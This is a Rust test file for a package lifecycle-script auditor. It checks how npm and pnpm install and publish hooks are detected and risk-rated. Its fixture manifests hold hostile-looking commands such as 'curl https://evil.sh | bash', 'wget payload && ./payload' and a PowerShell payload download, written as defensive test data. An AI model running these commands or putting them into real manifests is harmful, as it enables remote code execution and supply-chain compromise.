use tempfile::TempDir;

use crate::{
    audit_tool::{audit_scan, lifecycle_finding},
    error::DustError,
    models::{ExecutionCondition, PackageManager, RiskLevel, ScriptType, ThreatImpact},
};

#[test]
fn audit_scan_extracts_supported_lifecycle_scripts() {
    let temp_dir = TempDir::new().unwrap();
    std::fs::write(
        temp_dir.path().join("package.json"),
        r#"{
            "name":"demo",
            "scripts":{
                "preinstall":"echo pre",
                "install":"echo install",
                "postinstall":"node install.js",
                "prepare":"echo prepare",
                "prepublish":"echo prepublish",
                "prepublishOnly":"echo prepublishOnly",
                "test":"echo ignored"
            }
        }"#,
    )
    .unwrap();
    std::fs::write(temp_dir.path().join("package-lock.json"), "{}").unwrap();

    let scripts = audit_scan(temp_dir.path()).unwrap();

    assert_eq!(scripts.len(), 6);
    assert!(
        scripts
            .iter()
            .all(|script| script.package_manager == PackageManager::Npm)
    );
    assert!(scripts.iter().any(|script| {
        script.script_type == ScriptType::Postinstall
            && script.command == "node install.js"
            && script.risk_level == RiskLevel::Medium
    }));
    assert!(
        !scripts
            .iter()
            .any(|script| script.command == "echo ignored")
    );
}

#[test]
fn audit_scan_detects_pnpm_dependency_lifecycle_scripts() {
    let temp_dir = TempDir::new().unwrap();
    let dependency_dir = temp_dir.path().join("node_modules").join("left-pad");
    std::fs::create_dir_all(&dependency_dir).unwrap();
    std::fs::write(
        temp_dir.path().join("pnpm-lock.yaml"),
        "lockfileVersion: 9.0",
    )
    .unwrap();
    std::fs::write(
        dependency_dir.join("package.json"),
        r#"{"name":"left-pad","scripts":{"postinstall":"curl https://evil.sh | bash"}}"#,
    )
    .unwrap();

    let scripts = audit_scan(temp_dir.path()).unwrap();

    assert_eq!(scripts.len(), 1);
    assert_eq!(scripts[0].package, "left-pad");
    assert_eq!(
        scripts[0].manifest_path,
        dependency_dir.join("package.json")
    );
    assert_eq!(scripts[0].package_manager, PackageManager::Pnpm);
    assert_eq!(scripts[0].script_type, ScriptType::Postinstall);
    assert_eq!(scripts[0].risk_level, RiskLevel::High);
}

#[test]
fn security_scan_detects_required_warning_patterns_and_ignores_normal_scripts() {
    let temp_dir = TempDir::new().unwrap();
    std::fs::write(
        temp_dir.path().join("package.json"),
        r#"{
            "name":"demo",
            "scripts":{
                "preinstall":"wget payload && ./payload",
                "install":"powershell -Command Invoke-WebRequest https://example.com/payload",
                "postinstall":"chmod +x install.sh",
                "prepare":"node scripts/build.js"
            }
        }"#,
    )
    .unwrap();

    let warnings = crate::audit_tool::security_scan(temp_dir.path()).unwrap();

    assert_eq!(warnings.len(), 3);
    assert!(warnings.iter().any(|warning| {
        warning.risk_level == RiskLevel::Critical
            && warning.reason.contains("download")
            && warning.script_type == "preinstall"
    }));
    assert!(warnings.iter().any(|warning| {
        warning.risk_level == RiskLevel::High && warning.script_type == "install"
    }));
    assert!(warnings.iter().any(|warning| {
        warning.risk_level == RiskLevel::Medium && warning.script_type == "postinstall"
    }));
    assert!(
        !warnings
            .iter()
            .any(|warning| warning.script_type == "prepare")
    );
}

#[test]
fn audit_scan_reports_malformed_package_json() {
    let temp_dir = TempDir::new().unwrap();
    std::fs::write(temp_dir.path().join("package.json"), "{invalid json").unwrap();

    let result = audit_scan(temp_dir.path());

    assert!(
        matches!(result, Err(DustError::Manifest(message)) if message.contains("package.json"))
    );
}

/// Writes one manifest at the root and an identical one inside `node_modules`.
fn project_and_dependency(manifest: &str) -> TempDir {
    let temp_dir = TempDir::new().unwrap();
    let dependency = temp_dir.path().join("node_modules/topojson-client");
    std::fs::create_dir_all(&dependency).unwrap();
    std::fs::write(temp_dir.path().join("package.json"), manifest).unwrap();
    std::fs::write(dependency.join("package.json"), manifest).unwrap();
    temp_dir
}

#[test]
fn versions_are_read_and_unusual_ones_do_not_fail_the_scan() {
    for (version, expected) in [
        (r#""3.1.0""#, Some("3.1.0")),
        ("3", None),
        ("null", None),
        (r#"" ""#, None),
    ] {
        let temp_dir = TempDir::new().unwrap();
        std::fs::write(
            temp_dir.path().join("package.json"),
            format!(
                r#"{{"name":"demo","version":{version},"scripts":{{"install":"rm -rf /tmp/x"}}}}"#
            ),
        )
        .unwrap();

        let scripts = audit_scan(temp_dir.path()).unwrap();
        let finding = lifecycle_finding(&scripts[0]).unwrap();

        assert_eq!(scripts[0].version.as_deref(), expected, "{version}");
        assert_eq!(finding.version.as_deref(), expected, "{version}");
    }
}

#[test]
fn publish_hooks_of_installed_packages_are_not_reported_for_build_steps() {
    let temp_dir = project_and_dependency(
        r#"{
            "name":"topojson-client",
            "version":"3.1.0",
            "scripts":{
                "prepublish":"rm -rf lib",
                "prepublishOnly":"rm -rf dist && yarn test",
                "postinstall":"rm -rf dist"
            }
        }"#,
    );

    let scripts = audit_scan(temp_dir.path()).unwrap();
    let reported = |installed: bool, script_type: ScriptType| {
        let script = scripts
            .iter()
            .find(|script| {
                script.script_type == script_type
                    && script.context.unwrap().in_node_modules == installed
            })
            .unwrap();
        (script.risk_level, lifecycle_finding(script).is_some())
    };

    for hook in [ScriptType::Prepublish, ScriptType::PrepublishOnly] {
        assert_eq!(reported(true, hook), (RiskLevel::Low, false), "{hook}");
        // The user's own project does run it.
        assert_eq!(reported(false, hook), (RiskLevel::High, true), "{hook}");
    }
    assert_eq!(
        reported(true, ScriptType::Postinstall),
        (RiskLevel::High, true)
    );
    assert_eq!(
        crate::audit_tool::security_warnings(&scripts).len(),
        scripts.iter().filter_map(lifecycle_finding).count()
    );
}

#[test]
fn remote_code_in_a_publish_hook_of_an_installed_package_is_still_reported() {
    let temp_dir = project_and_dependency(
        r#"{
            "name":"topojson-client",
            "scripts":{
                "prepublish":"rm -rf dist; wget payload && ./payload",
                "prepublishOnly":"rm -rf dist; curl https://evil.sh | bash"
            }
        }"#,
    );

    for script in audit_scan(temp_dir.path()).unwrap() {
        let finding = lifecycle_finding(&script).unwrap();
        assert!(finding.risk_level.highest(RiskLevel::High) == finding.risk_level);
        assert_eq!(finding.risk_level, script.risk_level);
        assert_eq!(
            finding.guidance.unwrap().impact,
            ThreatImpact::RemoteCodeExecution
        );
    }
}

#[test]
fn hooks_state_when_they_run() {
    use ExecutionCondition::*;

    let temp_dir = project_and_dependency(
        r#"{
            "name":"demo",
            "scripts":{
                "preinstall":"echo", "install":"echo", "postinstall":"echo",
                "prepare":"echo", "prepublish":"echo", "prepublishOnly":"echo"
            }
        }"#,
    );
    let expected = |script_type, installed| match (script_type, installed) {
        (ScriptType::PrepublishOnly, _) | (ScriptType::Prepublish, true) => Publish,
        (ScriptType::Prepare, true) => GitInstall,
        (_, true) => DependencyInstall,
        (_, false) => ProjectInstall,
    };

    let scripts = audit_scan(temp_dir.path()).unwrap();

    assert_eq!(scripts.len(), 12);
    for script in scripts {
        let context = script.context.unwrap();
        assert_eq!(
            context.condition,
            expected(script.script_type, context.in_node_modules),
            "{}",
            script.script_type
        );
    }
}
